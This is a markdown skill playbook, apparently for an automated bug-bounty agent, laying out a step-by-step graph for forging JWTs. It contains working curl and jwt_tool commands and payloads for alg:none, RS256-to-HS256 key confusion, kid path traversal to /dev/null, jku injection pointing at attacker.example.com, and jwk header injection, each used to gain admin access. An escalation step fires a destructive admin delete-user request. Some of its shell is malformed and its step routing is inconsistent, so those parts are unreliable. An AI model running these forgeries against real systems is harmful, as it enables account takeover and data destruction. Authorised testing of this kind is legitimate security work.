---
name: hunt-jwt-crypto
description: "Hunt JWT cryptographic failures — alg:none signature-stripping, RS256→HS256 key-confusion, kid/jku/jwk header injection that let an attacker forge tokens for any identity without secrets. Targets apps using JWT Bearer tokens or cookies for auth. Critical when forged token grants admin access or other user data. Related skills: hunt-ato (JWT as ATO path), hunt-auth-bypass (SSO token trust), hunt-api-misconfig (non-crypto JWT handling)."
sources: hackerone_public
report_count: 6
format: roadmap-v1
---

## PRECONDITIONS

signals:
  - "JWT authentication: Authorization: Bearer eyJ... or Set-Cookie: token=eyJ..."
  - "JWT issuance: login responses contain token field or JWT cookies"
  - "JWT validation endpoints: protected routes verify JWT signature"
  - "Public key discovery: /.well-known/jwks.json, /jwks, or public key in JS bundle"
requires:
  - "Application authenticates users with JWT (HS256/RS256) and validates signatures server-side"
  - "JWT contains identity claims (sub, role, etc.) used for authorization"
skip_if:
  - "Application uses opaque tokens, session cookies, or no JWT validation"
  - "All JWT validation properly verifies signature with known secret/key"
  - "JWT algorithm fixed to RS256 with public key verification only"
related_skills:
  hunt-ato: "JWT can be used for account takeover - this skill focuses on crypto flaws"
  hunt-auth-bypass: "JWT is one SSO token type; this covers crypto forgery specifically"
  hunt-api-misconfig: "Non-crypto JWT issues are separate from signature forgery"

## GRAPH

### 1. DETECT_JWT
type: probe
action: "Identify JWT authentication mechanism and token locations"
run: |
  # Search for JWT patterns in responses
  grep -R "eyJ" ./src/ --include="*.js" --include="*.html"
  # Check auth headers on protected endpoints
  curl -sI "https://$TARGET/api/protected" | grep -i "authorization"
  # Look for JWKS endpoints
  curl -s "https://$TARGET/.well-known/jwks.json"
pass: "JWT tokens found in responses or headers, and validation endpoints identified" → 2. DECODE_TOKEN
fail: "No JWT tokens or validation found" → 6. NOT_VULNERABLE
note: "JWT presence is prerequisite; without it, crypto flaws cannot exist"

### 2. DECODE_TOKEN
 type: detect
action: "Decode a real token to extract header (alg) and payload structure"
run: |
  # Get a valid token from login or cookie
  TOKEN=$(curl -s "https://$TARGET/api/login" | jq -r '.token // empty')
  # If cookie-based, extract from response headers
  TOKEN=$(curl -s -c - "https://$TARGET/api/login" | grep -i "token=" | head -1 | cut -d'=' -f2)
  # Decode header and payload
  HEADER=$(echo $TOKEN | cut -d'.' -f1 | base64 -d - | jq .)
  PAYLOAD=$(echo $TOKEN | cut -d'.' -f2 | base64 -d - | jq .)
  echo "Header: $HEADER"
  echo "Payload claims: $(echo $PAYLOAD | jq -r 'keys | join(", ")')"
pass: "Token decoded successfully, showing alg and claim structure" → 3. TRY_ALG_NONE
fail: "Token extraction or decoding failed" → 6. NOT_VULNERABLE
note: "Capture real token to match payload shape and identify claim names for forgery"

### 3. TRY_ALG_NONE
 type: forge
action: "Forge token with alg:none and edited payload"
run: |
  # Extract real payload structure from decoded token
  REAL_PAYLOAD=$(echo $TOKEN | cut -d'.' -f2 | base64 -d -)
  # Create admin payload matching real structure
  ADMIN_PAYLOAD=$(echo $REAL_PAYLOAD | jq 'with_entries(.role = "admin", .sub = "administrator")')
  # Create JWT with alg:none (no signature)
  FORGED=$(echo -n "$HEADER_ALG_NONE" | base64 -w0 | tr -d '\n' ".$(echo -n $ADMIN_PAYLOAD | base64 -w0 | tr -d '\n')")
  # Add trailing dot for no signature
  FORGED=$FORGED"."
  # Test token on protected endpoint
  curl -H "Authorization: Bearer $FORGED" -s "https://$TARGET/api/admin"
pass: "Token accepted, returns admin-protected content" → 4. ESCALATE_ADMIN
fail: "Token rejected (401/403)" → 5. TRY_KEY_CONFUSION
note: "alg:none is highest-yield; if fails, proceed to key confusion"

### 4. ESCALATE_ADMIN
 type: exploit
action: "Access admin endpoint with forged token to prove impact"
run: |
  # Verify admin access leads to privileged actions
  curl -H "Authorization: Bearer $FORGED" -s "https://$TARGET/api/admin/users"
  # Try admin action if available (delete user, etc.)
  curl -X POST -H "Authorization: Bearer $FORGED" -s "https://$TARGET/api/admin/delete?user_id=1"
pass: "Admin data accessed or action completed successfully" → 7. WRITE_FINDING
fail: "Only limited admin view or 401" → 7. WRITE_FINDING
note: "Proof requires cross-identity data access or admin action completion"

### 5. TRY_KEY_CONFUSION
 type: forge
action: "Forge token using RS256→HS256 key confusion"
run: |
  # Get RSA public key from JWKS
  curl -s "https://$TARGET/.well-known/jwks.json" | jq -r '.keys[0].n' | base64 -d - > modulus.bin
  # Convert to PEM format
  openssl rsa -pubin -in modulus.bin -out public.pem
  # Extract real payload structure
  REAL_PAYLOAD=$(echo $TOKEN | cut -d'.' -f2 | base64 -d -)
  # Create admin payload
  ADMIN_PAYLOAD=$(echo $REAL_PAYLOAD | jq 'with_entries(.role = "admin", .sub = "administrator")')
  # Sign with HS256 using public key as secret
  FORGED=$(echo -n "$HEADER_RS256" | base64 -w0 | tr -d '\n' ".$(echo -n $ADMIN_PAYLOAD | base64 -w0 | tr -d '\n')")
  # Get JWKS key ID for kid
  KID=$(curl -s "https://$TARGET/.well-known/jwks.json" | jq -r '.keys[0].kid')
  # Add kid header and sign with HS256
  FORGED_KID=$(jwt_tool $TOKEN -X k -pk public.pem -I "{\"alg\":\"HS256\", \"kid\": \"$KID\"}" -P "$(echo -n $ADMIN_PAYLOAD | base64 -w0 | tr -d '\n')")
  # Test token
  curl -H "Authorization: Bearer $FORGED_KID" -s "https://$TARGET/api/admin"
pass: "Key-confused token accepted" → 4. ESCALATE_ADMIN
fail: "Token rejected" → 6. NOT_VULNERABLE
note: "Requires RSA public key; use JWKS or embedded key in real tokens"

### 6. TRY_KID_INJECTION
 type: forge
action: "Forge token with kid pointing to dangerous file/endpoint"
run: |
  # Use empty secret via null kid
  FORGED=$(jwt_tool $TOKEN -X a -I "{\"alg\":\"HS256\", \"kid\": \"../../../../../../../dev/null\"}")
  # Test with empty secret signature
  curl -H "Authorization: Bearer $FORGED" -s "https://$TARGET/api/admin"
pass: "Null-secret token accepted" → 4. ESCALATE_ADMIN
fail: "Token rejected" → 6. NOT_VULNERABLE
note: "Works when verifier loads HMAC key from file path"

### 7. TRY_JKU_INJECTION
 type: forge
action: "Forge token with jku pointing to attacker-controlled JWKS"
run: |
  # Host attacker JWKS (out of scope - assume reachable)
  ATTACKER_JWKS="https://attacker.example.com/mywks.json"
  FORGED=$(jwt_tool $TOKEN -X a -I "{\"alg\":\"RS256\", \"jku\": \"$ATTACKER_JWKS\"}")
  # Sign with attacker's private key
  # (requires separate key generation - assumed done)
  curl -H "Authorization: Bearer $FORGED" -s "https://$TARGET/api/admin"
pass: "JKU-injected token accepted using attacker key" → 4. ESCALATE_ADMIN
fail: "Token rejected or jku not allowed" → 6. NOT_VULNERABLE
note: "Requires jku allowlist bypass or open-redirect to attacker domain"

### 8. TRY_JWK_INJECTION
 type: forge
action: "Forge token with embedded attacker-controlled JWK in header"
run: |
  # Generate attacker RSA keypair (out of scope)
  # Embed attacker public key in header
  HEADER=$(echo -n '{"alg":"RS256","jwk":{"kty":"RSA","n":"<attacker_modulus>","e":"AQAB"}}' | base64 -w0 | tr -d '\n')
  FORGED=$(echo -n "$HEADER" | base64 -w0 | tr -d '\n' ".$(echo -n $ADMIN_PAYLOAD | base64 -w0 | tr -d '\n').$(echo -n 'attacker_signature' | base64 -w0 | tr -d '\n')")
  curl -H "Authorization: Bearer $FORGED" -s "https://$TARGET/api/admin"
pass: "JWK-injected token accepted" → 4. ESCALATE_ADMIN
fail: "Token rejected" → 6. NOT_VULNERABLE
note: "Works when verifier trusts jwk header without provenance check"

### 9. WRITE_FINDING
 type: report
severity: Critical
title: "JWT Crypto Forgery — Admin access via {forge_method}"
evidence:
  - "Forged token with alg:none or key-confused signature that bypassed validation"
  - "Admin endpoint response showing privileged data or completed admin action"
  - "Screenshot of admin dashboard accessed with forged token"
note: "Critical severity when forging admin access; High when accessing other user data"

### 10. NOT_VULNERABLE
 type: report
severity: none
action: "JWT validation appears properly secured - no crypto forgery vectors found. Record and move on."

## PAYLOADS

### ALG_NONE_FORGE
format: jwt
alg: "none"
header: {"alg":"none","typ":"JWT"}
payload: {"sub":"administrator","role":"admin","...": "..."}
signature: ""

### KEY_CONFUSION_FORGE
format: jwt
alg: "HS256"
header: {"alg":"HS256","kid":"<jwks-key-id>"}
payload: {"sub":"administrator","role":"admin","...": "..."}
signature: signed_with_public_key_as_secret

### KID_NULL_FORGE
format: jwt
alg: "HS256"
header: {"alg":"HS256","kid":"../../../../../../../dev/null"}
payload: {"sub":"administrator"}
signature: signed_with_empty_secret

## VALIDATION

Before reporting, confirm ALL three:
1. The forged JWT is accepted by a protected endpoint (200/302) where the victim token would work
2. The token grants access to data/actions belonging to another user or admin privileges
3. Evidence shows cross-identity data retrieval (other user emails, admin list) OR completed admin action (user deletion, privilege change)

False positives:
- Forged token works only for your own account = not a finding
- Token accepted but returns only public/unrestricted data = validate impact level
- JWT without signature (alg:none) rejected = crypto flaw patched

## CHAINS

| Finding | Chain to | Combined impact |
|---|---|---|
| JWT forgery enables admin login | hunt-ato | Full account takeover via token forgery |
| JWT forgery bypasses SSO trust | hunt-auth-bypass | Compromise SSO session through token manipulation |
| JWT key confusion exposes all users | hunt-api-misconfig | From crypto flaw to data breach via key reuse |
| JWT admin access leads to privilege escalation | hunt-privilege-escalation | Admin token enables further system compromise |

## REFERENCES

- JWT RFC 7519: https://rfc-editor.org/rfc/rfc7519.html
- JWT Attack Cheat Sheet: https://github.com/OWASP/CheatSheets/blob/master/cheatsheets/JSON_Web_Token_Cheat_Sheet.md
- jwt_tool: https://github.com/OWASP/jwt-tool
- Nuclei JWT templates: https://github.com/projectdiscovery/nuclei-templates/tree/master/jwt
